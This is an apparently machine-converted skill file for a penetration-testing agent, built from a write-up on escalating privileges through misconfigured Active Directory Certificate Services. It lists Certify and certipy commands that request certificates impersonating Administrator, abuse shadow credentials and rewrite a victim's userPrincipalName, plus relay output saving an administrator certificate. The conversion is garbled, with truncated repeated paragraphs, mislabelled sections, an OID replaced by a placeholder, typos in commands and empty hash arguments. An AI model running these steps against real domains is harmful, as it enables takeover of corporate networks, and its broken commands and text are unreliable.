---
id: challenge-ad-cs-domain-escalation-55f9f4
name: AD CS Domain Escalation
description: Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.local domain part: This modification does not violate constraints, given that Administrator@corp.local 
category: misc
triggers: [ad cs domain escalation, ai_prompt_injection, unknown, domain, escalation]
tools: [file, john]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-770647d7e55e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket, bloodhound]
---
# AD CS Domain Escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-770647d7e55e.json` (`TECH-7A3F48DC475F28B8`)
**Source validation:** `imported`

## When to use

- AD CS Domain Escalation
- ai_prompt_injection
- Unknown

## Steps

### 1. Explanation

The second abuse scenario is a variation of the first one: 1. Enrollment rights are granted to low-privileged users by the Enterprise CA. 2. The requirement for manager approval is disabled. 3. The need for authorized signatures is omitted. 4. An overly permissive security descriptor on the certificate template grants certificate enrollment rights to low-privileged users. 5. The certificate template is defined to include the Any Purpose EKU or no EKU. The Any Purpose EKU permits a certificate to Documented artifact: (&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage={target_ip}.0)(!(pkiextendedkeyusage=*))))

### 2. Abuse

To verify whether the setting is activated, organizations can utilize the following command with certutil.exe: This operation essentially employs remote registry access, hence, an alternative approach might be: Tools like Certify and Certipy are capable of detecting this misconfiguration and exploiting it: To alter these settings, assuming one possesses domain administrative rights or equivalent, the following command can be executed from any workstation: To disable this configuration in your en

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

### 3. Abuse (command 2)

To verify whether the setting is activated, organizations can utilize the following command with certutil.exe: This operation essentially employs remote registry access, hence, an alternative approach might be: Tools like Certify and Certipy are capable of detecting this misconfiguration and exploiting it: To alter these settings, assuming one possesses domain administrative rights or equivalent, the following command can be executed from any workstation: To disable this configuration in your en

```bash
reg.exe query \\\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

### 4. Abuse (command 3)

To verify whether the setting is activated, organizations can utilize the following command with certutil.exe: This operation essentially employs remote registry access, hence, an alternative approach might be: Tools like Certify and Certipy are capable of detecting this misconfiguration and exploiting it: To alter these settings, assuming one possesses domain administrative rights or equivalent, the following command can be executed from any workstation: To disable this configuration in your en

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

### 5. **Abuse**

Certify’s cas enumerates enabled HTTP AD CS endpoints: The msPKI-Enrollment-Servers property is used by enterprise Certificate Authorities (CAs) to store Certificate Enrollment Service (CES) endpoints. These endpoints can be parsed and listed by utilizing the tool Certutil.exe:

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

**Expected:** Certify.exe cas ... certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA

### 6. Abuse with [Certipy](https://github.com/ly4k/Certipy)

The request for a certificate is made by Certipy by default based on the template Machine or User, determined by whether the account name being relayed ends in $. The specification of an alternative template can be achieved through the use of the -template parameter. A technique like PetitPotam can then be employed to coerce authentication. When dealing with domain controllers, the specification of -template DomainController is required.

**Expected:** certipy relay -ca ca.corp.local Certipy v4.0.0 - by Oliver Lyak (ly4k) [*] Targeting http://ca.corp.local/certsrv/certfnsh.asp [*] Listening on 0.0.0.0:445 [*] Requesting certificate for 'CORP\\Administrator' based on the template 'User' [*] Got certificate with UPN 'Administrator@corp.local' [*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500' [*] Saved certificate and private key to 'administrator.pfx' [*] Exiting...

### 7. Abuse Scenario

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.loc

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

### 8. Abuse Scenario (command 2)

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.loc

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

### 9. Abuse Scenario (command 3)

Suppose John@corp.local holds GenericWrite permissions over Jane@corp.local, with the goal to compromise Administrator@corp.local. The ESC9 certificate template, which Jane@corp.local is permitted to enroll in, is configured with the CT_FLAG_NO_SECURITY_EXTENSION flag in its msPKI-Enrollment-Flag setting. Initially, Jane's hash is acquired using Shadow Credentials, thanks to John's GenericWrite: Subsequently, Jane's userPrincipalName is modified to Administrator, purposely omitting the @corp.loc

```bash
certipy req -username jane@corp.local -hashes  -ca corp-DC-CA -template ESC9
```

### 10. Abuse Case 1

With StrongCertificateBindingEnforcement configured as 0, an account A with GenericWrite permissions can be exploited to compromise any account B. For instance, having GenericWrite permissions over Jane@corp.local, an attacker aims to compromise Administrator@corp.local. The procedure mirrors ESC9, allowing any certificate template to be utilized. Initially, Jane's hash is retrieved using Shadow Credentials, exploiting the GenericWrite. Subsequently, Jane's userPrincipalName is altered to Admini

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

### 11. Abuse Case 1 (command 2)

With StrongCertificateBindingEnforcement configured as 0, an account A with GenericWrite permissions can be exploited to compromise any account B. For instance, having GenericWrite permissions over Jane@corp.local, an attacker aims to compromise Administrator@corp.local. The procedure mirrors ESC9, allowing any certificate template to be utilized. Initially, Jane's hash is retrieved using Shadow Credentials, exploiting the GenericWrite. Subsequently, Jane's userPrincipalName is altered to Admini

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

### 12. Abuse Case 1 (command 3)

With StrongCertificateBindingEnforcement configured as 0, an account A with GenericWrite permissions can be exploited to compromise any account B. For instance, having GenericWrite permissions over Jane@corp.local, an attacker aims to compromise Administrator@corp.local. The procedure mirrors ESC9, allowing any certificate template to be utilized. Initially, Jane's hash is retrieved using Shadow Credentials, exploiting the GenericWrite. Subsequently, Jane's userPrincipalName is altered to Admini

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes
```

## Placeholders to review

`CA_HOST`, `CA_NAME`, `HKEY_LOCAL_MACHINE`, `SYSTEM`, `PSPKI`, `ESC9`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
